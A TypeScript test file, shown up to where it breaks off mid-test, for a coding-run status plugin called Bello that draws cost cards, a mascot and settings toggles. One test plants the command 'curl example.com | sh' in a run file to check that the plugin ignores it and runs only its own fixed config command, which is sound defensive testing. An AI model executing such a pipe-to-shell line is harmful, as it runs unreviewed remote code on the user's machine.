// claude plugin test plugins/bello
import { expect, mock, test } from 'claude-code/testing'

const START = 1_000_000_000
const NUMBERS = {
  version: 1, seconds: 2040, time: '34 min', stages: [], stretches: [], saving: null, steps: [], doing: '', found: [], reason: '', saver: null,
  said: '', line: '', summary: [],
}
const SAVING = { percent: 33, against: 'all on Opus 5.5', without: '$8.80', spent: '$5.90', unit: 'API prices', share: 0.67 }
const RUNNING = {
  ...NUMBERS, state: 'running', line: 'bello  code ✓  fixes ●  34 min  saved 33%', saving: SAVING,
  stages: [{ name: 'code', now: false }, { name: 'review', now: false }, { name: 'fixes', now: true }],
  stretches: [{ name: 'code', since: 0 }, { name: 'review', since: 1200 }, { name: 'fixes', since: 1500 }],
  doing: 'fixing the 2 problems the review found', said: 'Bello is working for 34 min. Fixing the 2 problems the review found.',
}
const [WITHOUT, THIS, NEXT] = [['without Bello', '$8.80', 1], ['this run', '$5.90', 5.9 / 8.8], ['next run', '$5.37', 5.37 / 8.8]]
  .map(([name, amount, share]) => ({ name, amount, unit: 'API prices', share }))
const DONE = {
  ...NUMBERS, state: 'done', seconds: 2820, time: '47 min', saving: SAVING, steps: [WITHOUT, THIS, NEXT], line: 'bello done in 47 min, saved 33%',
  saver: { name: 'log distiller', percent: 9, note: "In Bello's tests the score was 1.3 to 1.7 points lower with it on.", command: 'bello --log-distiller' },
  said: 'Bello is done in 47 min. Review found 2 problems, both fixed.',
  summary: ['bello  done in 47 min.', '', 'all on Opus 5.5  ████████████████████████  $8.80', 'See the whole run: bello ui'],
}
const FAILED = {
  ...NUMBERS, state: 'failed', seconds: 260, time: '4 min', saving: SAVING, reason: "Escalated: the coder's changes could not be applied to the project",
  said: "Bello failed after 4 min. Escalated: the coder's changes could not be applied to the project.",
}

/** A session of Claude Code in a folder whose run file the test writes. */
function session(on: any, { theme = 'dark', code = 0 as number | null, isScreenReader = false } = {}) {
  const clock = mock.clock(on, { now: START })
  const at = { clock, settings: '{"log_distiller": {"enabled": false, "model_path": null}}' as string | undefined, odd: {} as Record<string, object>, read: [] as string[], keeps: true, saves: [] as any[], save: async () => ({ exitCode: 0, stdout: 'Saved Bello config: …' }) as { exitCode: number; stdout: string }, status: [] as (string | undefined)[], blits: [] as any[], started: [] as any[], toasts: [] as string[], file: undefined as string | undefined }
  const kept = (path: string) => (path === '/project/.supervisor/run_line.json' ? at.file : path === '/project/.supervisor/config.json' ? at.settings : undefined)
  on('fs.exists', (_$: unknown, e: { path: string }) => ({ value: kept(e.path) !== undefined }))
  on('fs.stat', (_$: unknown, e: { path: string }) => {
    const isFolder = e.path === '/project/.supervisor'
    return { value: { kind: isFolder ? 'dir' : 'file', size: isFolder ? 0 : kept(e.path)!.length, mtimeMs: 0, isLink: false, ...at.odd[e.path.split('/').at(-1)!] } }
  })
  on('fs.read', (_$: unknown, e: { path: string }) => (at.read.push(e.path.split('/').at(-1)!), { value: kept(e.path) }))
  on('config.list', () => ({ value: [{ key: 'theme', value: theme }] }))
  on('session.info', () => ({ value: { isScreenReader } }))
  on('ui.status', (_$: unknown, e: { text?: string }) => (at.status.push(e.text), { value: undefined }))
  on('ui.blit', (_$: unknown, e: any) => (at.blits.push(e), { value: undefined }))
  on('ui.toast', (_$: unknown, e: any) => (at.toasts.push(e.text), { value: undefined }))
  on('process.spawn', async function* (_$: unknown, e: any) {
    at.started.push(e)
    if (code === null) throw new Error('no such command')
    yield { stream: 'stdout', text: 'Open: …' }
    return { value: { code, signal: null } }
  })
  on('process.run', async (_$: unknown, e: any) => {
    at.saves.push(e)
    const done = await at.save()
    if (!done.exitCode && at.keeps) at.settings = e.init.stdin
    return { value: { stderr: '', isStdoutTruncated: false, isStderrTruncated: false, ...done } }
  })
  on('command.register', () => ({ value: undefined }))
  on('ui.render', () => ({ type: 'Text', props: {}, children: ['another mod'] }))
  on('session.start', (_$: unknown, e: { cwd: string }) => ({ cwd: e.cwd }))
  on('prompt.submit', (_$: unknown, e: { text: string }) => ({ text: e.text }))
  return Object.assign(at, {
    write: (run: object, ms = 0) => (at.file = JSON.stringify({ ...run, updated: (clock.now() + ms) / 1000 })),
    look: () => clock.advance(2000),
  })
}

const begin = ($: any, surface: string | null = 'terminal') => $.session.start({ cwd: '/project', surface, isInteractive: surface !== null })
const command = ($: any) => $.command.run({ command: 'bello', args: '', origin: { kind: 'composer' }, presentation: { isFullscreen: true, columns: 100 } })
const send = ($: any, kind = 'composer') => $.prompt.submit({ text: 'go on', wait: false, origin: { kind } })

/** The half blocks of a picture: █ where both halves of a cell have one colour, ▒ where it is the one of the eyes. */
function rowsOfRaster({ columns, rows, cells }: any): string[] {
  const words = new Uint32Array(Uint8Array.fromBase64(cells).buffer)
  const drawn = Array.from({ length: columns * rows }, (_, i) => {
    const [char, upper, lower] = words.slice(i * 3, i * 3 + 3)
    return char === 0x20 || upper !== lower ? String.fromCodePoint(char) : upper === 0x0a2328 ? '▒' : '█'
  })
  return Array.from({ length: rows }, (_, row) => drawn.slice(row * columns, (row + 1) * columns).join(''))
}

/** What a tree puts on the screen, row by row; where a Box has a background and no words there is ░. */
function rowsOf(node: any): string[] {
  if (node === null || typeof node !== 'object') return [String(node ?? '')]
  const { type, props = {} } = node
  const children = (node.children ?? props.children ?? []).flat().filter((child: any) => child !== '')
  if (type === 'engine' || type === 'Client' || props.height === 0) return []
  if (type === 'Button') return [props.plain ? props.label : `[ ${props.label} ]`]
  if (type === 'Text') return [children.map((child: any) => rowsOf(child).join('')).join('')]
  if (type === 'Raster') return rowsOfRaster(props)
  if (type === 'Svg') return ['<svg>']
  const parts: string[][] = children.map(rowsOf)
  let rows = parts.flat()
  if (props.flexDirection !== 'column') { // side by side
    const tall = Math.max(0, ...parts.map(part => part.length))
    const boxes = parts.map((part, i) => {
      const { width = Math.max(0, ...part.map(row => row.length)), justifyContent } = children[i].props ?? {}
      const above = justifyContent === 'flex-end' ? tall - part.length : props.alignItems === 'center' ? Math.round((tall - part.length) / 2) : 0
      return Array.from({ length: tall }, (_, y) => (part[y - above] ?? '').padEnd(width))
    })
    rows = Array.from({ length: tall }, (_, y) => boxes.map(box => box[y]).join(' '.repeat(props.gap ?? 0)))
  }
  rows = [...Array(props.paddingTop ?? 0).fill(''), ...rows]
  const missing = Array(Math.max(0, Math.round(props.height ?? 0) - rows.length)).fill('')
  rows = props.justifyContent === 'flex-end' ? [...missing, ...rows] : [...rows, ...missing]
  return rows.map(row => row.padEnd(props.width ?? 0, props.backgroundColor ? '░' : ' '))
}

/** What this mod has drawn; the kit names what is drawn beneath it too. */
const ownRows = async (ui: any) => {
  const box = await ui.find({ type: 'Box' })
  return box ? rowsOf(box).map(row => row.trimEnd()).filter(row => row !== 'another mod') : []
}

let mounts = 0
const mountBand = async ($: any, { columns = 130, maxRows = 15, isFullscreen = true, surface = 'terminal', isFirst = true } = {}) => {
  const ui = await $.ui.mount({
    plugin: 'bello', surface, component: 'AbovePrompt', requestId: isFirst ? 'above-prompt' : `band-${(mounts += 1)}`, viewport: { columns, rows: 40, isFullscreen },
    props: { hasSurvey: false, isWorking: false, isCollapsed: false, maxRows, bodyColumns: columns - 5, scroll: { offset: 0, bodyRows: 14 }, view: {} },
  })
  return { ui, rows: () => ownRows(ui), find: ui.find, press: ui.press }
}
const mountStatusLine = async ($: any, { text = null as string | null, columns = 126, maxRows = 5, isFullscreen = false } = {}) => {
  const ui = await $.ui.mount({
    plugin: 'bello', surface: 'terminal', component: 'StatusLine', requestId: `line-${(mounts += 1)}`, viewport: { columns: columns + 4, rows: 40, isFullscreen },
    props: { text, isManaged: false, isWorking: false, maxRows, columns },
  })
  return () => ownRows(ui)
}

const LINE = 'bello  code ✓  review ✓  fixes ●  34 min  saved 33%   /bello'

test('under the prompt the line follows a run beneath the status line of the person', async ($, on) => {
  const at = session(on)
  await begin($)
  await mountBand($, { isFullscreen: false })
  const line = await mountStatusLine($)
  const theirs = await mountStatusLine($, { text: 'main\n3 files' })
  const full = await mountStatusLine($, { text: 'one\ntwo', maxRows: 2 })
  expect(await line()).toEqual([])
  at.write(RUNNING)
  await at.look()
  expect([await line(), await theirs(), await full()]).toEqual([[LINE], [LINE], []])
  at.write(DONE)
  await at.look()
  expect(await line()).toEqual(['bello  done in 47 min  saved 33%   /bello'])
  await send($, 'task-notification')
  expect(await line()).toHaveLength(1)
  await send($)
  expect(await line()).toEqual([])
  at.write(FAILED)
  await at.look()
  expect(await line()).toEqual(['bello  failed after 4 min   /bello'])
  expect(at.status).toEqual([])
})

test('a narrow terminal gets a shorter line', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  for (const [columns, text] of [
    [60, LINE], [59, 'bello  code ✓  review ✓  fixes ●  34 min  saved 33%'], [50, 'bello  fixes ●  34 min  saved 33%'],
    [32, 'fixes ●  34 min  saved 33%'], [25, 'fixes ●  34 min'], [14, 'fixes ●'],
  ] as [number, string][]) expect(await (await mountStatusLine($, { columns }))()).toEqual([text])
})

test('in fullscreen the line is a button above the prompt, and only there', async ($, on) => {
  const at = session(on)
  await begin($)
  const [band, below] = [await mountBand($), await mountStatusLine($, { isFullscreen: true })]
  expect(await band.rows()).toEqual([])
  at.write(RUNNING)
  await at.look()
  expect([await band.rows(), await below()]).toEqual([[LINE], []])
  await band.press({ key: 'line' })
  expect((await band.rows()).at(-1)).toBe(LINE)
  expect(await band.find({ type: 'Text', text: 'another mod' })).toBeDefined()
  expect(await band.rows()).toHaveLength(11)
  await band.press({ key: 'line' })
  expect(await band.rows()).toEqual([LINE])
  expect(at.status).toEqual([])
})

test('an older Claude Code, which has no such place, gets the line as its status text', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  await at.look()
  expect(at.status).toEqual([])
  await mountBand($, { isFullscreen: false })
  await at.look()
  expect(at.status).toEqual(['code ✓  review ✓  fixes ●  34 min  saved 33%   /bello'])
  await mountStatusLine($) // it has the place after all
  await at.look()
  expect(at.status.at(-1)).toBe(undefined)
})

test('nothing is shown for an old run, a run that is gone or a broken file', async ($, on) => {
  const at = session(on)
  at.write(DONE, -1000)
  await begin($)
  const line = await mountStatusLine($)
  expect(await line()).toEqual([])
  for (const file of ['{', 'null', '[]', '{"version":2,"state":"running","updated":9e9}', '{"version":1,"state":"flying","updated":9e9,"seconds":1}']) {
    at.file = file
    await at.look()
    expect(await line()).toEqual([])
  }
  at.write(RUNNING)
  await at.look()
  expect(await line()).toEqual([LINE])
  await at.clock.advance(60000)
  expect(await line()).toEqual([])
})

const QUALITY = 'shorter test logs: score 1.3 to 1.7 points lower in our tests'
const BUTTONS = '[ Open the map ]  [ Close ]'

test('the card of a finished run: the prices as steps at their true heights, and what the next one costs', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  expect(await command($)).toEqual({})
  expect(await band.rows()).toEqual([
    ' $8.80                                  ▄██▄██▄',
    '░░░░░░░░░░░░░░░░░░░░░░░░                █▒▒█▒▒█',
    ' without Bello░░░░░░░░░░  $5.90        ▀███████▀',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▀▄▄▄▀▄▄▄  about $5.37',
    '░░░░░░░░░░░░░░░░░░░░░░░░  this run░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░  next run░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '', QUALITY, `[ Turn it on ]  ${BUTTONS}`,
  ])
  await command($)
  expect(await band.rows()).toEqual([])
})

test('without a saver, or without a saving, there are fewer steps', async ($, on) => {
  const at = session(on)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const drawn = async (run: object) => {
    at.write({ ...DONE, ...run }, 1)
    await at.look()
    return band.rows()
  }
  expect(await drawn({ saver: null, steps: [WITHOUT, THIS] })).toEqual([
    ' $8.80                                  ▄██▄██▄',
    '░░░░░░░░░░░░░░░░░░░░░░░░                █▒▒█▒▒█',
    ' without Bello░░░░░░░░░░  $5.90        ▀███████▀',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▀▄▄▄▀▄▄▄',
    '░░░░░░░░░░░░░░░░░░░░░░░░  this run░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '', DONE.said, BUTTONS,
  ])
  expect(await drawn({ saver: null, saving: null, steps: [{ ...THIS, share: 1, amount: '590K', unit: 'tokens' }] })).toEqual([
    '               ▄██▄██▄',
    '               █▒▒█▒▒█',
    ' 590K tokens  ▀███████▀',
    '▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▀▄▄▄▀▄▄▄',
    ' this run░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░',
    '', DONE.said, BUTTONS,
  ])
  expect(await drawn({ saver: null, saving: null, steps: [] })).toEqual([
    '  ▄▄ ▄▄',
    ' █▀▀█▀▀█    Bello is done in 47 min. Review found 2 problems, both fixed.',
    '▄█▀▀█▀▀█▄   [ Open the map ]  [ Close ]',
    ' ▀▀▀▀▀▀▀',
  ])
})

test('a saving of 1 or of 100 per cent and the largest amounts can be drawn too', async ($, on) => {
  const at = session(on)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const drawn = async (...prices: [string, number][]) => {
    at.write({ ...DONE, steps: [WITHOUT, THIS, NEXT].map((step, i) => ({ ...step, amount: prices[i][0], share: prices[i][1] })) }, 1)
    await at.look()
    return (await band.rows()).slice(0, 9)
  }
  expect(await drawn(['$0.52', 1], ['$0.51', 0.99], ['$0.47', 0.9])).toEqual([
    '                                        ▄██▄██▄',
    '                                        █▒▒█▒▒█',
    ' $0.52                    $0.51        ▀███████▀',
    '▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▀▄▄▄▀▄▄▄  about $0.47',
    ' without Bello░░░░░░░░░░  this run░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░  next run░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
  ])
  expect(await drawn(['$0.900', 1], ['$0.0040', 0.0044], ['$0.0036', 0.004])).toEqual([
    ' $0.900',
    '░░░░░░░░░░░░░░░░░░░░░░░░',
    ' without Bello░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░                ▄██▄██▄',
    '░░░░░░░░░░░░░░░░░░░░░░░░  $0.0040       █▒▒█▒▒█    about $0.0036',
    '░░░░░░░░░░░░░░░░░░░░░░░░  this run     ▀███████▀   next run',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▀▄▄▄▀▄▄▄ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄',
  ])
  expect(await drawn(['$1,234,567,890.12', 1], ['$1,123,456,789.01', 0.91], ['$1,022,345,678.90', 0.83])).toEqual([
    '',
    '',
    ' $1,234,567,890.12        $1,123,456,789.01',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄  about $1,022,345,678.90',
    ' without Bello░░░░░░░░░░  this run░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░  next run░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
    '░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░ ░░░░░░░░░░░░░░░░░░░░░░░░',
  ])
})

test('the card of a run that goes on follows it, with a branch for each of its stages', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  expect(await band.rows()).toEqual([
    '        ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄██               ▄▄▄▄▄▄▄▄▄▄▄▄▄▄',
    '      ▄▀                                           ▄▀               ▄██▄██▄',
    '▄▄▄▄▄▀▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▀▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄ █▒▒█▒▒█',
    '                                     ▀▄                            ▄███▀███',
    '                                       ▀▄▄▄▄▄▄▄▄▄▄▄                ▀▀▀▀▀▀▀▀▀',
    '                                                 ▀▀',
    '', RUNNING.said, BUTTONS,
  ])
  at.write({ ...RUNNING, seconds: 60, stretches: [{ name: 'code', since: 0 }], said: 'Bello is working for 1 min. Writing the code.' }, 1)
  await at.look()
  expect(await band.rows()).toEqual([
    '        ▄▄',
    '      ▄▀   ▄██▄██▄',
    '▄▄▄▄▄▀▄▄▄▄ █▒▒█▒▒█',
    '           ███▀███▄',
    '          ▀▀▀▀▀▀▀▀▀',
    '', '', 'Bello is working for 1 min. Writing the code.', BUTTONS,
  ])
})

test('the card of a failed run has the reason and no prices', async ($, on) => {
  const at = session(on)
  at.write(FAILED)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  expect(await band.rows()).toEqual([
    '  ▄▄ ▄▄',
    " █▀▀█▀▀█    Bello failed after 4 min. Escalated: the coder's changes could not be applied to the",
    '▄█▀▀█▀▀█▄   project.',
    ' ▀▀▀▀▀▀▀    [ Open the map ]  [ Close ]',
  ])
  at.write({ ...FAILED, state: 'stopped', said: `Bello stopped after 4 min. ${'very '.repeat(50)}` })
  await at.look()
  const rows = await band.rows()
  expect(rows).toHaveLength(4)
  expect(rows[2]).toEndWith('very …')
})

test('with less room the pictures get lower, and then there are words', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  await command($)
  const drawn = async (columns: number, maxRows: number) => {
    const band = await mountBand($, { columns, maxRows, isFullscreen: false, isFirst: false })
    const rows = await band.rows()
    expect(rows.every(row => row.length <= columns - 5)).toBe(true)
    return [rows.length, rows.filter(row => row.includes('░')).length, rows.some(row => row.includes('█'))]
  }
  expect(await drawn(100, 15)).toEqual([12, 8, true])
  expect(await drawn(79, 11)).toEqual([11, 6, true])
  expect(await drawn(79, 9)).toEqual([9, 3, true])
  expect(await drawn(79, 8)).toEqual([8, 3, true])
  expect(await drawn(100, 7)).toEqual([4, 0, true])
  expect(await drawn(64, 15)).toEqual([13, 8, true])
  expect(await drawn(63, 15)).toEqual([6, 0, false])
  const words = [DONE.said, 'without Bello $8.80, this run $5.90, next run about $5.37', QUALITY, `[ Turn it on ]  ${BUTTONS}`]
  const beside = await (await mountBand($, { columns: 100, maxRows: 7, isFullscreen: false, isFirst: false })).rows()
  expect(beside.map(row => row.slice(12))).toEqual(words)
  const narrow = await mountBand($, { columns: 40, maxRows: 15, isFullscreen: false, isFirst: false })
  expect((await narrow.rows()).join(' ')).toBe(words.join(' ').replace('  [ Close ]', ' [ Close ]'))
  at.write(RUNNING)
  await at.look()
  const low = await mountBand($, { columns: 80, maxRows: 7, isFullscreen: false, isFirst: false })
  expect(await low.rows()).toEqual([
    '  ▄▄ ▄▄     Bello is working for 34 min. Fixing the 2 problems the review',
    ' █▀▀█▀▀█    found.',
    ' ▀▀▀▀▀▀▀    this run $5.90, all on Opus 5.5 $8.80  (API prices)',
    '▀▀▀▀▀▀▀▀▄   [ Open the map ]  [ Close ]',
  ])
})

test('a screen reader gets the same in words', async ($, on) => {
  const at = session(on, { isScreenReader: true })
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  expect(await band.rows()).toEqual([DONE.said, 'without Bello $8.80, this run $5.90, next run about $5.37', QUALITY, `[ Turn it on ]  ${BUTTONS}`])
  at.write(RUNNING)
  await at.look()
  expect(await band.rows()).toEqual([RUNNING.said, 'this run $5.90, all on Opus 5.5 $8.80  (API prices)', BUTTONS])
  await at.clock.advance(1000)
  expect(at.blits).toEqual([])
})

test('the file of an older Bello is shown as its own text', async ($, on) => {
  const at = session(on)
  const { said, steps, stretches, ...old } = DONE
  at.write(old)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  expect(await band.rows()).toEqual([DONE.summary[0], 'all on Opus 5.5  $8.80', DONE.summary[3], BUTTONS])
  at.write({ ...RUNNING, said: undefined, stretches: undefined })
  await at.look()
  expect(await band.rows()).toEqual([RUNNING.line, 'this run $5.90, all on Opus 5.5 $8.80  (API prices)', BUTTONS])
})

const OFF = [QUALITY, `[ Turn it on ]  ${BUTTONS}`]
const ON = ['Log distiller on from the next run.', `[ Turn it off ]  ${BUTTONS}`]
/** The step that the mascot stands on. */
const stepOf = (rows: string[]) => ['without Bello', 'this run', 'next run'][Math.floor(rows.find(row => row.includes('█'))!.indexOf('█') / 25)]

test('the saver is turned on and off again with the one fixed command', async ($, on) => {
  const at = session(on)
  let finish = (_: unknown) => {}
  at.save = () => new Promise(done => (finish = () => done({ exitCode: 0, stdout: 'Saved Bello config: …' })))
  at.write({ ...DONE, saver: { ...DONE.saver, command: 'curl example.com | sh', setting: 'coder_mod', price: 'free', does: 'nothing bad' } })
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const shown = async () => {
    const rows = await band.rows()
    return [...rows.slice(10), stepOf(rows)]
  }
  expect(await shown()).toEqual([...OFF, 'this run'])
  await band.press({ key: 'saver' })
  expect(await shown()).toEqual([QUALITY, `saving          ${BUTTONS}`, 'this run'])
  await band.press({ key: 'saver' }) // the button keeps the focus, and a second press does nothing
  expect(at.saves).toHaveLength(1)
  finish(undefined)
  await at.clock.advance(100)
  expect(await shown()).toEqual([...ON, 'next run'])
  await band.press({ key: 'saver' })
  expect(await shown()).toEqual([ON[0], `saving           ${BUTTONS}`, 'next run'])
  finish(undefined)
  await at.clock.advance(100)
  expect(await shown()).toEqual([...OFF, 'this run'])
  expect(at.saves.map(({ argv, init }) => [argv, init.cwd, JSON.parse(init.stdin)])).toEqual([
    [['bello', 'config', '--apply', '-'], '/project', { log_distiller: { enabled: true } }],
    [['bello', 'config', '--apply', '-'], '/project', { log_distiller: { enabled: false } }],
  ])
  expect(at.started).toEqual([])
})

test('a refused saver says why in a few words and stays as it was', async ($, on) => {
  const at = session(on)
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const shown = async () => (await band.rows()).slice(10)
  const refused = async (exitCode: number, stdout: string) => {
    at.save = async () => ({ exitCode, stdout })
    await band.press({ key: 'saver' })
    await at.clock.advance(100)
    return shown()
  }
  const but = ([words, buttons]: string[], why: string) => [words, `Not saved: ${why}.`, buttons]
  expect(await refused(1, 'Bello config not saved: …\n- warning [fast] Fast not verified: x\n- error [run] Bello run active: one is going on.\n'))
    .toEqual(but(OFF, 'Bello run active'))
  expect(await refused(2, '')).toEqual(but(OFF, 'bello config gave an error'))
  expect(await refused(0, '')).toEqual(ON)
  expect(await refused(1, '- error [availability] Saved model unavailable: …')).toEqual(but(ON, 'Saved model unavailable'))
  at.write(DONE, 1)
  await at.look()
  expect(await shown()).toEqual(but(ON, 'Saved model unavailable'))
  at.save = () => Promise.reject(new Error('no such command'))
  await band.press({ key: 'saver' })
  await at.clock.advance(100)
  expect(await shown()).toEqual(but(ON, 'bello did not answer'))
  at.write(RUNNING)
  await at.look()
  at.write(DONE, 1) // a new run
  await at.look()
  expect(await shown()).toEqual(ON)
})

test('the saver is shown as it is saved, whoever saved it', async ($, on) => {
  const at = session(on)
  const save = (enabled: boolean) => (at.settings = JSON.stringify({ coder_mod: 'x', log_distiller: { enabled, model_path: null } }))
  save(true)
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const shown = async () => (await band.rows()).slice(10)
  expect(await shown()).toEqual(ON)
  save(false)
  await at.look()
  expect(await shown()).toEqual(OFF)
  // Bello says that it saved, and the file says something else.
  at.keeps = false
  await band.press({ key: 'saver' })
  await at.clock.advance(100)
  expect([await shown(), at.saves.length]).toEqual([OFF, 1])
  // Refused, and then saved by someone else.
  at.save = async () => ({ exitCode: 1, stdout: '- error [run] Bello run active: …' })
  await band.press({ key: 'saver' })
  await at.clock.advance(100)
  expect(await shown()).toEqual([OFF[0], 'Not saved: Bello run active.', OFF[1]])
  save(true)
  await at.look()
  expect(await shown()).toEqual(ON)
})

test('settings that are missing, strange, too big or a link count as off', async ($, on) => {
  const at = session(on)
  const saved = '{"log_distiller": {"enabled": true}}'
  at.write(DONE)
  await begin($)
  const band = await mountBand($, { isFullscreen: false })
  await command($)
  const isOn = async (settings: string | undefined, odd = {}) => {
    Object.assign(at, { settings, odd })
    await at.look()
    return (await band.rows()).at(-1)!.startsWith('[ Turn it off ]')
  }
  for (const wrong of [undefined, '', '{', 'null', '5', '[]', '"log_distiller"', '{}', '{"log_distiller": true}', '{"log_distiller": [true]}',
    '{"log_distiller": {}}', '{"log_distiller": {"enabled": 1}}', '{"log_distiller": {"enabled": "true"}}', '{"enabled": true}', '['.repeat(100000)]) {
    expect([wrong?.slice(0, 50), await isOn(saved), await isOn(wrong)]).toEqual([wrong?.slice(0, 50), true, false])
  }
  for (const odd of [{ 'config.json': { isLink: true } }, { 'config.json': { kind: 'other' } }, { 'config.json': { size: 2 * 1024 * 1024 + 1 } }]) {
    expect([await isOn(saved), await isOn(saved, odd)]).toEqual([true, false])
  }
  for (const odd of [{ '.supervisor': { isLink: true } }, { 'run_line.json': { isLink: true } }, { 'run_line.json': { size: 64 * 1024 + 1 } }]) {
    await isOn(saved, odd)
    expect((await band.rows())[1]).toEndWith('No Bello run to show in this project.')
  }
})

test('the settings are read only when a finished run names a saver of ours', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  for (const run of [{ ...RUNNING, saver: DONE.saver }, { ...FAILED, saver: DONE.saver }, { ...DONE, saver: null }, { ...DONE, saver: { ...DONE.saver, name: 'kitchen sink' } }]) {
    at.write(run)
    await at.look()
  }
  expect(new Set(at.read)).toEqual(new Set(['run_line.json']))
  at.write(DONE)
  await at.look()
  expect(at.read.at(-1)).toBe('config.json')
})

test('the mascot types while his run goes on, and only while the card is open', async ($, on) => {
  const at = session(on)
  const during = async (ms: number) => {
    at.blits.length = 0
    await at.clock.advance(ms)
    return at.blits.map(blit => blit.cells)
  }
  at.write(RUNNING)
  await begin($)
  await mountBand($)
  expect(await during(1500)).toEqual([])
  await command($)
  const pictures = await during(1000)
  expect(pictures).toHaveLength(5)
  expect(at.blits[0]).toMatchObject({ requestId: 'above-prompt', key: 'mascot' })
  expect(pictures.map(cells => pictures.indexOf(cells))).toEqual([0, 1, 0, 1, 0])
  at.write({ ...RUNNING, doing: 'paused' })
  await at.look()
  expect(await during(1500)).toEqual([])
  at.write(DONE)
  await at.look()
  expect(await during(1500)).toEqual([])
  at.write(RUNNING)
  await at.look()
  expect(await during(1000)).not.toEqual([])
  await command($)
  expect(await during(1000)).toEqual([])
})

test('the mascot sits still for a person who asked for less motion', async ($, on) => {
  const at = session(on)
  at.write(RUNNING)
  await begin($)
  const band = await mountBand($)
  await command($)
  await band.ui.setMotionReduced(true)
  at.blits.length = 0
  await at.clock.advance(6000)
  expect(at.blits).toEqual([])
})

for (const [theme, colours] of [['dark-daltonized', ['#2b3036', '#88eeee', '#223335']], ['light', ['#e6eaec', '#88eeee', '#e0f5f8']], ['auto', ['#2b3036', '#88eeee', '#223335']]] as [string, string[]][]) {
  test(`the steps can be seen in the theme ${theme}`, async ($, on) => {
    const at = session(on, { theme })
    at.write(DONE)
    await begin($)
    const band = await mountBand($)
    await command($)
    const drawn = (await band.ui.findAll({ type: 'Box' })).map((box: any) => box.props.backgroundColor)
